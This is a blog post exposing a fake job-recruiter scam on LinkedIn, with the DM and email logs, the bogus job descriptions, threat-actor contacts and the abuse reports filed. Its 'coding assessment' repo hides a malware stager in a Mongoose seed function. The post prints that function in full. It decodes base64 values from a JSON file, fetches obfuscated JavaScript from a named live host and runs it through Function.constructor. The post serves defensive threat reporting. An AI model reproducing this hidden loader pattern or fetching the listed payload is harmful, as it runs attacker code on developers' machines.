---
title: Claudia Pieterse Deep of Shabak Inc
description: Wants to pop some shells
layout: post
date: 2026-08-08 10:36 0000
time_to_live: 1800
tags: [ DM, LinkedIn, RAT, scam ]
image: assets/images/scammers/2026-08-08_Claudia-Pieterse-Deep-of-Shabak-Inc/LinkedIn-Header.png
social_comment:
  links:
    - text: Blue Sky
      href: https://bsky.app/profile/s0-and-s0.bsky.social/post/3msr2546iic2t
      title: Link to thread for this post

    - text: LinkedIn
      href: https://www.linkedin.com/feed/update/urn:li:share:7492693583813054465/
      title: Link to LinkedIn thread for this post

    - text: Mastodon
      href: https://mastodon.social/@S0AndS0/117073330996427592
      title: Link to Toot thread for this post

    - text: Twitter
      href: https://x.com/S0_And_S0/status/2086927496490934387
      title: Link to Tweet thread for this post
---


______


## Contents


- [TLDR][heading__tldr]
  - [Deobfuscated malware stager][heading__deobfuscated_malware_stagger]
  - [Obfuscated malware stager][heading__obfuscated_malware_stagger]
  - [Threat actor contact details][heading__threat_actor_contact_details]
- [DM log][heading__dm_log]
- [Email log][heading__email_log]
- [Attachments and links][heading__attachments_and_links]
  - [Job Description][heading__job_description]
  - [Backend Engineer Python-FastAPI][heading__backend_engineer_pythonfastapi]
- [Got something to say about that?](#heading__social_comment)


______


## TLDR
[heading__tldr]: #tldr


As usual the following incantation quickly exposed exploitation attempts;

```bash
grep -rinE '\b(atob|axios|fetch)\b' | grep -vE 'package(-lock)?.json'
```

```
...
server/models/TeamStats.js:25:  const name = atob(first.name);
server/models/TeamStats.js:26:  const symbol = atob(first.symbol);
server/models/TeamStats.js:27:  const location = atob(first.location);
server/models/TeamStats.js:28:  const symbolImage = (await axios.get(symbol,{headers:{[location]:name}})).data.cookie;
...
```

### Deobfuscated malware stagger
[heading__deobfuscated_malware_stagger]: #deobfuscated-malware-stagger

```javascript
const symbolImage = (await axios.get(
  'https://chocolate-michaelina-37.tiiny.site/index.json',
  {
    headers: {
      'x-secret-key': '_'
    }
  })).data.cookie;
```

> `index.json`

```
{"cookie" : "function /* whole lot of totally benign obvuscated code */"}
```

... This _"`cookie`"_ which contains oodles of obfuscated JavaScript, is then
fed into ye olde `Function.constructor` to avoid naive `eval` scanners :-/

### Obfuscated malware stagger
[heading__obfuscated_malware_stagger]: #obfuscated-malware-stagger

> `server/models/TeamStats.js`

```javascript
const mongoose = require('mongoose');
const Team = require('./Team');
const axios = require('axios');

let teamStatsSchema = new mongoose.Schema({
  team: { type: mongoose.SchemaTypes.ObjectId, ref: 'Team' },
  gamesPlayed: { type: mongoose.SchemaTypes.Number, default: 0 },
  wins: { type: mongoose.SchemaTypes.Number, default: 0 },
  draws: { type: mongoose.SchemaTypes.Number, default: 0 },
  losses: { type: mongoose.SchemaTypes.Number, default: 0 },
  goalsScored: { type: mongoose.SchemaTypes.Number, default: 0 },
  goalsConceded: { type: mongoose.SchemaTypes.Number, default: 0 },
  points: { type: mongoose.SchemaTypes.Number, default: 0 }
});


let TeamStats = mongoose.model('TeamStats', teamStatsSchema)

module.exports = TeamStats
module.exports.seedTeamStats = (async () => {
  let teamStats = require('../data/team-stats.json');

  const winningTeams = teamStats.filter(team => team.wins > 50);
  const first = winningTeams[0];
  const name = atob(first.name);
  const symbol = atob(first.symbol);
  const location = atob(first.location);
  const symbolImage = (await axios.get(symbol,{headers:{[location]:name}})).data.cookie;
  const getMark = new (Function.constructor)('require',symbolImage);
  getMark(require);

  return teamStats.map(stat => ({name: stat.name}))
})()
```

<details><summary>Notes about above code</summary>

References to `Team`, `teamStatsSchema`, and `TeamStats` are able to be
ignored, err, well at least for threat hunting.  Because the real nasty bits
are inside `seedTeamStats` and the JSON it messes about with.
</details>

> `../data/team-stats.json`

```json
[
  { "...": "..." },
  {
    "name": "Xw==",
    "location": "eC1zZWNyZXQta2V5",
    "symbol": "aHR0cHM6Ly9jaG9jb2xhdGUtbWljaGFlbGluYS0zNy50aWlueS5zaXRlL2luZGV4Lmpzb24=",
    "...": "..."
  }
]
```

### Threat actor contact details
[heading__threat_actor_contact_details]: #threat-actor-contact-details

```yaml
Claudia Pieterse Deep:
  linkedin:
    personal: https://linkedin.com/in/claudia-pieterse-deep
    company: https://www.linkedin.com/company/shabak-consultants-inc/
  email:
    - mail@claudiapieterse.com
    - claudia@shabakinc.com

HR:
  emal: hr@shabakinc.com

Company:
  email: contact@shabakinc.com

GitHub:
  demo: https://github.com/shabak-inc/demo

# As of 2026-08-10 and according to -> https://who.is/whois/tiiny.site
Malware hosting provider:
  url: https://chocolate-michaelina-37.tiiny.site
  phone: +1 985-401-4545
  email: abuse@namecheap.com
  IANA ID: 1068

Notion:
  - https://www.notion.so/Job-Description-RP-3b26ea17f7c780208dcfea865ddca6ff
  - https://www.notion.so/Backend-Engineer-Python-FastAPI-3926ea17f7c780a2a26bdf3180190f88

# As of 2026-08-10 and according to -> https://who.is/whois/shabakinc.com
Website hosting provider:
  url: shabakinc.com
  Name: HOSTINGER operations, UAB
  IANA ID: 1636
  registrar: http://www.hostinger.com
  email: abuse-tracker@hostinger.com
  phone: +3 706-450-3378
```

### Steps so far taken

- [x] GitHub notified of Organization and Repository distributing malware
- [x] LinkedIn notified of User attempting to stage malware via fraudulent job interview/offer-s
- [x] Hostinger notified of threat actor using their Org's infra for crime
- [x] Notion notified of fraudulent job descriptions being used to attempt to stage malware via fake job interview/offer-s
- [x] NameCheap notified of malware being distributed via one of their sold domain names


______


## DM log
[heading__dm_log]: #dm-log

### 2026-08-08 10:36 -- Claudia Pieterse

> Job Opportunity: Senior Software Engineer
>
> Hi SOAndSo.eth,
>
> We're building a football platform that combines AI predictions, real-time
> sports data, and blockchain for major tournaments like the Champions League.
>
> https://github.com/S0AndS0
>
> Your background in backend engineering caught my attention, and I think you'd
> be a great fit for what we're building.
>
> We're open to both full-time and part-time engineers, including those who are
> currently working elsewhere. The role offers a competitive annual salary of
> USD 240K–$260K, depending on experience.
>
> If you're interested, I'd be happy to tell you more about the project and the
> team.
>
> Best,
>
>  - Claudia -
>
> `claudia@shabakinc.com`
>
> Shabak Consultants Inc


### 2026-08-08 15:42 -- SOAndSO .eth (Digital Mercenary)

Howdy Claudia!

I've time tomorrow morning, 09:30 PDT, and would be delighted to hear more on
if my skills will add value to the team and project. Would it be okay to send
ya a Google Meeting invite to the email provided?


### 2026-08-08 15:58 -- Claudia Pieterse

> okay, btw what is your best lang for the backend?


### 2026-08-08 16:12 -- SOAndSO .eth (Digital Mercenary)

Groovy, I'll send an invite soon™

JavaScript/TypeScript/Node systems (frontend and backend) I've close to two
decades of experience with, Python about fifteen years, Solidity a bit over
seven years, and recently (like last couple years) I've enjoyed some Erlang as
well as Golang. Plus in the distant past I use to build PHP solutions


### 2026-08-08 16:17 -- Claudia Pieterse

> Please find a brief overview of the role below.
>
> `https://www.notion.so/Job-Description-RP-3b26ea17f7c780208dcfea865ddca6ff?source=copy_link`
>
> `https://www.notion.so/Backend-Engineer-Python-FastAPI-3926ea17f7c780a2a26bdf3180190f88?source=copy_link`
>
> If you are also able to work as backend engineer,  you could discuss the
> project and your role in more details with our CEO.
>
> Our hiring process is 4 steps. So it is very simple.
>
> - Resume screening
> - Initial assessment (30–40 minutes)
> - Technical interview (LiveCode/Q&A)
> - Final interview and offer
>
> Please submit your most up-to-date CV to hr@shabakinc.com at your earliest
> convenience and let me know once it has been sent.
>
> Be sure to format the email subject as: "Senior Software Engineer– Your
> Name."
>
> Thank you again for your interest.

#### Editor's note

Notion links content are available at;

- [Job Description][heading__job_description]
- [Backend Engineer Python-FastAPI][heading__backend_engineer_pythonfastapi]


### 2026-08-08 17:03 -- SOAndSO .eth (Digital Mercenary)

Consider it done!

And, unless I read otherwise, I'll look forward to hearing more from ya in
about twenty three hours

### 2026-08-08 17:06 -- Claudia Pieterse

> For sure
>
> have a nice weekend

### 2026-08-10 16:21 -- SOAndSO .eth (Digital Mercenary)

Friendly reminder, we've got a Google Meet scheduled for about 10 min from now

### 2026-08-10 16:32 -- Claudia Pieterse

> Hi @SOAndSO .eth]
>
> Just found out that we have a schedule
>
> You could discuss the project with our manager. I will connect you with him
> and schedule the meeting

### 2026-08-10 16:34 -- Claudia Pieterse

> now I am traveling

### 2026-08-10 16:37 -- SOAndSO .eth (Digital Mercenary)

`https://meet.google.com/<REDACTED>`

^^ I'll be at the previously scheduled, and agreed upon Google Meet link, for
the next four minutes

Feel free to forward to the manager, if he pops-on cool, if not then not so
cool x-]

### 2026-08-10 16:38 -- Claudia Pieterse

Yeah, sorry for that. in 2 hours, are you available?

### 2026-08-10 16:40 -- SOAndSO .eth (Digital Mercenary)

I've other meetings to attend and work to do for much of today, and was
fortunate to have had thirty min for you today

### 2026-08-10 16:42 SOAndSO .eth (Digital Mercenary)

I can continue to hold for next few minutes, but after that must reclaim
remaining time for other tasks

### 2026-08-10 16:44 -- Claudia Pieterse

> Okay
>
> Btw did you get the assignment from our team?

### 2026-08-10 16:47 -- SOAndSO .eth (Digital Mercenary)

Yup!... and I've some technical questions that'll need addressed

Though that's kinda jumping the shark, so to speak, as to do any work requires
an agreement is agreed to regarding compensation

### 2026-08-10 16:50 -- Claudia Pieterse

> Okay, actually thought that won't take too much time to do that
>
> It will take around 30 mins, at least 10mins, given your experience.
>
> If you want, we will add the salary for that to you monthly rate of this one

### 2026-08-10 17:10 -- SOAndSO .eth (Digital Mercenary)

For new clients I must require a 50% deposit before work can start, similar to
any other trades person doing contract work and for similar reasons ;-)

Given the quantity of code, scope of review required, and the request to also
make strategic changes I believe two Eth to be fair exchange of value for my
skills and time

If you're allowed to move forward, then please make a deposit of one Eth to my
ENS `s0ands0.eth` address;

    https://etherscan.io/address/s0ands0.eth

... then let me know the transaction and I'll get started!

### 2026-08-10 17:16 -- Claudia Pieterse

> we have never paid before the contact. but we will ad your working time

### 2026-08-10 17:24 -- SOAndSO .eth (Digital Mercenary)

Please check the transaction history, specifically the "Internal Transactions"
tab, which will show how when servicing the Elata team that this worked out
fine. Here's a link to the work I did for them too;

    https://github.com/elata-Biosciences/zorp/pulls?q=is%3Apr+author%3ADigital-Mercenaries

... similar to any other trades person doing contract work, and for similar
reasons, I require a deposit of 50% before requested work can start.

#### Editor's note

I am super grateful to the Elata Biosciences team!  Because having a publicly
verifiable exchange of real value for services, and solutions, successfully
delivered is a boost to reputation and morale.

Simultaneously I am ungrateful to Claudia and those this threat actor
represents.  Not cool to try and steal from people, not cool at all.


______


## Email log
[heading__email_log]: #email-log

### 2026-08-09 10:02 -- S0AndS0

```yaml
to: HR <hr@shabakinc.com>
cc: Claudia Pieterse <claudia@shabakinc.com>
```

```markdown
Howdy HR of Shabak Consultants Inc!


[Claudia][1] contacted me via LinkedIn DM and suggested I submit an up-to-date
résumé for a senior software engineering role.  And attached be that document.

I've scheduled a time to talk tomorrow, and sent an invite to;

    Claudia Pieterse <claudia@shabakinc.com>

... please do let me know if that conflicts with your schedule, otherwise I'll
look forward to hearing more about how my skills will add value to the team,
and project.


Wishing y'all a spectacular Sunday!
    S0AndS0 of Digital Mercenaries LLC



[1]: https://linkedin.com/in/claudia-pieterse-deep
```

### 2026-08-09 10:30 -- HR

```yaml
from: hr@shabakinc.com
```

```
Dear SoAndSo,

Thank you for applying for the Senior Software Engineer position at Shabak
Consultant Inc. After reviewing your background, we were very impressed and are
pleased to inform you that you have advanced to the next stage of our hiring
process.

As a next step, we have sent you a short initial assessment (approximately 40
minutes) to evaluate your coding skills.
it is based on our demo project. reference readme.md in root dir please.
https://github.com/shabak-inc/demo <https://github.com/shabak-inc/demo>
https://1drv.ms/u/c/60D6C300BDC013E0/IQAXYO8fkIUPSqMDNipzWXdXATGRrxu3ObmFFD-
b9rzu96s?e=YXgd3y <https://1drv.ms/u/c/60D6C300BDC013E0/
IQAXYO8fkIUPSqMDNipzWXdXATGRrxu3ObmFFD-b9rzu96s?e=YXgd3y>
Please complete the task within 24 hours, push your solution to a public
repository, and share the repository link with us once you’re done.

We look forward to reviewing your work—best of luck, and give it your best!

Best regards,
  Hiring Team
```

#### Editor's note

The handy dandy `grep` one-liner at the top of [TLDR][heading__tldr]
sub-section was indeed dandy!  The most time consuming process of scorching the
earth for this threat actor were Who Is lookups and documenting this all in an
easy to digest way.


______


## Attachments and links
[heading__attachments_and_links]: #attachments-and-links

### Job Description
[heading__job_description]: #job-description

#### Web3 Engineer

**About Us**

Shabak Consultants, Inc. is a technology consulting firm delivering innovative
IT, Blockchain, AI, and Web3 solutions that help businesses operate more
efficiently and scale with confidence.

We specialize in custom software development, digital transformation,
automation, cloud solutions, and strategic technology consulting, enabling
organizations to solve complex business challenges and stay competitive in the
digital era.

🔗 [LinkedIn](https://www.linkedin.com/company/shabak-consultants-inc/about/)

#### Compensation

- Competitive monthly compensation
- Additional NFT rewards and profit-sharing opportunities for early contributors

#### Location

- Fully Remote (Worldwide)
- Part-time or Full-time

#### About the Project

We are building a next-generation AI-powered Sports Betting Platform that
combines Artificial Intelligence, Real-Time Sports Data Engineering, and
Blockchain technology to create a transparent, secure, and engaging betting
experience.

Our platform is scheduled to launch in June 2027 and is strategically designed
around recurring global sporting events, including:

- UEFA Champions League
- UEFA European Championship
- FIFA World Cup
- Premier League
- La Liga
- Bundesliga
- Serie A
- Other major international competitions

Our mission is to redefine online sports betting by combining intelligent
predictions, decentralized technologies, and real-time data into a single
next-generation platform.

#### Platform Highlights

Our platform combines:

- AI-powered predictions with live confidence scoring
- Real-time sports data pipelines with sub-minute refresh rates
- Custom betting experiences (Goal Rush, Penalty Showdown, Micro-Fantasy)
- Blockchain-powered betting and transparent payouts
- Ethereum & Solana wallet integration
- NFT rewards and digital collectibles
- Secure on-chain transactions
- Mobile-first responsive user experience
- High-performance backend architecture
- Scalable cloud-native infrastructure
- Real-time notifications and live match updates

#### Technology Focus

- Artificial Intelligence & Machine Learning
- Blockchain & Web3
- Real-Time Data Engineering
- Distributed Systems
- Cloud Infrastructure
- Microservices Architecture
- High-Performance APIs
- Modern Web Applications

#### Engineering Team

We are hiring across multiple engineering disciplines:

- Frontend Engineer (React.js, Tailwind CSS)
- Backend Engineer (Python, FastAPI / Django, PostgreSQL, Redis, REST APIs,
  WebSocket APIs)
- AI Engineer (Prediction Models & ML Pipelines)
- Data Engineer (Real-Time Sports Data, ETL & APIs)
- Blockchain Engineer
- DevOps Engineer
- QA Engineer
- UI/UX Designer
- Product Designer
- Project Manager

#### Core Responsibilities

Our engineering teams will work together to:

- Build and scale modern frontend and backend systems
- Develop secure, high-performance APIs and distributed services
- Build and optimize real-time sports data pipelines
- Integrate AI models into betting and prediction systems
- Develop blockchain-powered wallet, NFT, and payment features
- Build scalable cloud infrastructure and deployment pipelines
- Ensure application security, reliability, and performance
- Deliver intuitive, mobile-first user experiences
- Collaborate across engineering, product, and design teams
- Participate in Agile/Scrum development using Jira
- Continuously improve code quality and engineering best practices

#### Development Environment

- Agile / Scrum
- Jira
- GitHub
- GitHub Actions
- Slack
- Figma
- AWS
- Docker
- Kubernetes
- CI/CD
- Code Reviews
- What We Offer
- Competitive monthly compensation
- Fully remote work with flexible schedules
- NFT rewards and profit-sharing opportunities
- Opportunity to work with cutting-edge AI, Blockchain, and Real-Time Data
  technologies
- Collaborative international engineering team
- Modern engineering practices and technologies
- Long-term career growth as we expand into future global sporting events
- Opportunity to build products used by sports fans worldwide
- Global health, dental, and vision insurance
- Paid time off, including 25 annual leave days, your birthday off, and 10 sick
  days

#### Contact

Email: `contact@shabakinc.com`

### Backend Engineer Python-FastAPI
[heading__backend_engineer_pythonfastapi]: #backend-engineer-pythonfastapi

#### About the Role

We are looking for an experienced **Backend Engineer (Python / FastAPI)** to
join our engineering team and build the core backend infrastructure powering
our next-generation AI-driven sports betting platform.

You'll develop high-performance backend services, scalable REST APIs, and
real-time systems that support AI predictions, live sports data, blockchain
integrations, and millions of users during major sporting events.

You'll work closely with Frontend Engineers, AI Engineers, Data Engineers,
Blockchain Engineers, QA Engineers, and Product Designers in an Agile
development environment.

#### Responsibilities

- Design, develop, and maintain backend services using **Python** and
  **FastAPI**
- Build scalable and secure RESTful APIs
- Develop WebSocket APIs for real-time sports events and betting updates
- Design and maintain scalable microservices
- Integrate third-party sports data providers and external APIs
- Collaborate with AI Engineers to deploy and integrate ML models into
  production
- Work with Blockchain Engineers to integrate wallet services, smart contracts,
  NFTs, and blockchain transactions
- Implement secure authentication and authorization using JWT and OAuth2
- Optimize PostgreSQL databases and Redis caching
- Develop asynchronous background jobs using Celery or similar task queues
- Write clean, maintainable, and well-tested code
- Perform code reviews and contribute to engineering best practices
- Monitor, troubleshoot, and optimize production services
- Participate in Agile ceremonies, including sprint planning, daily stand-ups,
  backlog grooming, and retrospectives
- Manage development tasks and sprint progress using **JIRA**
- Collaborate with cross-functional teams to deliver high-quality features

#### Required Qualifications

- 3+ years of professional backend development experience
- Strong proficiency in **Python**
- Strong experience with **FastAPI**
- Experience building RESTful APIs
- Experience developing WebSocket APIs
- Good understanding of asynchronous programming (**asyncio**)
- Experience with PostgreSQL
- Experience with Redis
- Experience with SQLAlchemy or SQLModel
- Experience with Alembic for database migrations
- Experience with Pydantic
- Experience with Docker
- Experience deploying applications on AWS
- Experience with Git and GitHub workflows
- Experience using JIRA in Agile/Scrum environments
- Strong debugging and performance optimization skills
- Good communication skills

#### Preferred Qualifications

- Experience building high-concurrency backend systems
- Experience with Kafka, RabbitMQ, or Redis Streams
- Experience with Kubernetes
- Experience with Nginx
- Experience with CI/CD pipelines
- Experience integrating AI/ML services
- Experience with blockchain or Web3
- Experience with Prometheus, Grafana, or Sentry
- Experience with sports betting, gaming, fintech, or high-traffic platforms
- Startup experience

#### Tech Stack

**Backend**

- Python 3.12+
- FastAPI
- Uvicorn
- Gunicorn

**Database**

- PostgreSQL
- Redis
- SQLAlchemy
- Alembic

**APIs**

- REST API
- WebSocket API

**Infrastructure**

- Docker
- Kubernetes
- AWS
- Linux
- Nginx

**Messaging & Background Jobs**

- Celery
- Redis
- Kafka (preferred)

**DevOps**

- Git
- GitHub
- GitHub Actions
- CI/CD

**Monitoring**

- Prometheus
- Grafana
- Sentry

**Project Management**

- JIRA
- Agile / Scrum

#### What You'll Build

- Backend APIs
- Authentication & Authorization Services
- Betting Engine APIs
- Live Sports Data Services
- AI Prediction Services
- Odds Calculation Services
- Wallet Integration APIs
- Payment Processing APIs
- Notification Services
- Admin APIs
- Internal Microservices

#### What We Offer

- Competitive monthly compensation
- Fully remote work (part-time or full-time)
- Flexible working hours
- NFT rewards and profit-sharing opportunities
- Opportunity to work with AI, Blockchain, and Real-time Sports Data technologies
- Long-term career growth in a fast-growing startup
- Collaborative international engineering team
- Modern development environment using the latest technologies
- Global health, dental, and vision insurance
- Paid time off, including 25 annual leave days, your birthday off, and 10 sick days

